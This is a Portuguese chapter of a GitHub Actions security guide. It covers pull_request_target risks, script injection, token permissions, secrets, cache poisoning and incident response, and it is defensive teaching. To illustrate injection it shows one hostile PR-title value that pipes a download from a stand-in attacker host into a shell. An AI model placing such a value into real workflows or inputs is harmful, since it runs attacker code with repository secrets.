# GitHub Actions: segurança

A pergunta que organiza tudo: **quem escolhe o código que roda, e o que esse código alcança?** O perigo aparece quando código de
desconhecido encontra segredo, token de escrita, cache confiável ou a sua máquina.

## Confiança por evento

| Situação | Token | Segredos | Cache |
|---|---|---|---|
| `push`, `workflow_dispatch`, `schedule` | O configurado | Sim | Escreve |
| `pull_request` do próprio repositório | O configurado | Sim | Escreve só no escopo do PR |
| `pull_request` de fork | Leitura | Não | Só no escopo do PR |
| PR do Dependabot | Leitura | Só os do Dependabot | Só no escopo do PR |
| `pull_request_target`, `issue_comment`, `workflow_run` | **Escrita possível** | **Sim** | Só lê o da principal |

[oficial]

## `pull_request_target` e o *pwn request*

Esse evento roda com os poderes do repositório, para rotular ou comentar em PR de fork. Se o workflow **baixa e executa** o código
do PR (`cargo test`, `npm install`, um script), entregou os segredos a quem abriu o PR.

Situação em dezembro de 2026: [oficial]
- Bloqueado por padrão em repositório **público** desde 02/12/2026, salvo política de eventos que o permita.
- O `actions/checkout` recusa código de fork nele. Um `git fetch` ou `gh pr checkout` num `run` **não** é barrado.

Regra: use `pull_request`. Precisa comentar com o resultado? Dois workflows: o primeiro, `pull_request`, sem poder, gera um
artefato; o segundo, `workflow_run`, com poder, lê o artefato **como dado** (valide número e tamanho) e nunca o executa.

## Injeção de script

`${{ }}` é trocado pelo texto **antes** de o shell rodar. Um PR com o título `"; curl mal.exemplo | sh; "` vira comando.

```yaml
name: Título
on: pull_request
permissions:
  contents: read
jobs:
  conferir:
    runs-on: ubuntu-24.04
    timeout-minutes: 5
    steps:
      # ERRADO: run: echo "${{ github.event.pull_request.title }}"
      - env:
          TITULO: ${{ github.event.pull_request.title }}
        run: |
          if [[ ${#TITULO} -gt 72 ]]; then
            echo "::error::Título com mais de 72 caracteres"
            exit 1
          fi
```

- Suspeitos: título, corpo, comentário, nome de branch (`head_ref`), mensagem e autor de commit, nome de arquivo, `inputs`, saída
  de passo que leu algo disso.
- A variável precisa estar entre aspas no shell. No `pwsh`, use `$env:TITULO`.
- Também vale para `actions/github-script`: passe por `env` e leia `process.env`.
- Gravar texto de fora em `$GITHUB_ENV` ou `$GITHUB_PATH` dá controle dos passos seguintes.
- O próprio log é um canal: linha de fora que começa com `::` pode virar comando do workflow.

## `GITHUB_TOKEN`

Nasce com cada job e morre com ele. É sempre preferível a um token pessoal.

- `permissions: contents: read` no topo, e mais só no job que precisa. Ao declarar uma permissão, **todas as outras viram nenhuma**.
- `permissions: {}` para job que não fala com o GitHub.

| Tarefa | Permissão |
|---|---|
| Baixar o código | `contents: read` |
| Criar release ou tag | `contents: write` |
| Comentar em PR | `pull-requests: write` |
| Publicar imagem no ghcr | `packages: write` |
| Enviar resultado do CodeQL | `security-events: write` |
| Criar deployment | `deployments: write` |
| Entrar na nuvem por OIDC | `id-token: write` |
| Gerar atestado | `id-token: write` e `attestations: write` |

`contents: write` permite **publicar release e empurrar código** em branch sem proteção. Num job com esse poder, rode o mínimo
de código de terceiros: separe "construir" (leitura) de "publicar" (escrita, só baixa o artefato).

## Segredos

- Precedência: ambiente, depois repositório, depois organização. Até 48 KB cada.
- Passe só ao **passo** que usa, por `env`. No topo do workflow, toda action enxerga.
- Um segredo por valor. JSON inteiro como segredo não é mascarado por partes.
- Segredo vazio não dá erro: confira e falhe com mensagem clara.
- Segredo de publicação vai num **ambiente** com regra de branch ou tag. O segredo só é entregue após a regra passar.
- Isso não protege em runner próprio, onde os jobs não são isolados. [oficial]

## Cache envenenado

Cache não tem dono nem assinatura. Em maio de 2026, um PR de fork contra o TanStack rodou por `pull_request_target`, gravou um cache
adulterado, e horas depois o workflow de release o restaurou e publicou pacotes maliciosos. O PR já estava fechado e sem
mudanças visíveis. [relato]

Hoje os eventos de pouca confiança só leem o cache da principal, por padrão. Ainda assim: **release não restaura cache**, e
`cache-mode: write` em evento de pouca confiança reabre o buraco.

## Runner próprio

Em [Runners](actions-runners.md#runner-próprio-com-segurança). Resumo: nunca para PR de desconhecido.

## Políticas

Em Settings > Actions: [oficial]

| Onde | O quê |
|---|---|
| General | Quais actions podem rodar; exigir SHA completo; aprovação para PR de fork; token padrão só leitura; Actions pode ou não criar e aprovar PR |
| Policies | Que **eventos** e que **pessoas** podem disparar; exigir lockfile |

O modo de avaliação (mostra o que seria bloqueado, sem bloquear) é só do Enterprise Cloud. Nos outros, comece pela política
restrita a um workflow. "Policy insights" mostra o que foi barrado.

Proteja `.github/` com CODEOWNERS e revisão. Quem muda o workflow manda na esteira.

## Atestar o que se publica

```yaml
name: Publicar com atestado
on:
  push:
    tags: ["v*"]
permissions:
  contents: read
jobs:
  construir:
    runs-on: ubuntu-24.04
    timeout-minutes: 30
    permissions:
      contents: read
      id-token: write
      attestations: write
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - run: cargo build --release --locked
      - uses: actions/attest@v4
        with:
          subject-path: target/release/app
```

Quem recebe confere com `gh attestation verify app -R dono/repositorio`. Em Free, Pro e Team, só para repositório público. O atestado
prova de onde veio, não que é seguro. [oficial]

## Ferramentas

| Ferramenta | Pega |
|---|---|
| `actionlint` | Sintaxe, expressão, ShellCheck, parte das injeções |
| `zizmor` | Injeção, permissão, action solta, credencial persistida, cache |
| CodeQL para `actions` | Fluxo de dado de fora até o `run` |
| OpenSSF Scorecard | Nota geral do repositório |

O zizmor acusa também o que tem baixo risco no seu caso. Trate cada achado: conserte ou ignore **com motivo** no arquivo.

## Se houve ataque

1. Desative o workflow e, se for o caso, o runner.
2. Troque **todos** os segredos que os jobs do período enxergavam.
3. Procure nos logs, branches, tags, releases, pacotes e *deploy keys* o que não foi você.
4. Apague caches. Reinstale o runner próprio.
5. Republique artefatos do período a partir de um commit conferido.

Fontes deste capítulo: [bibliografia](bibliografia.md#github-actions-segurança).
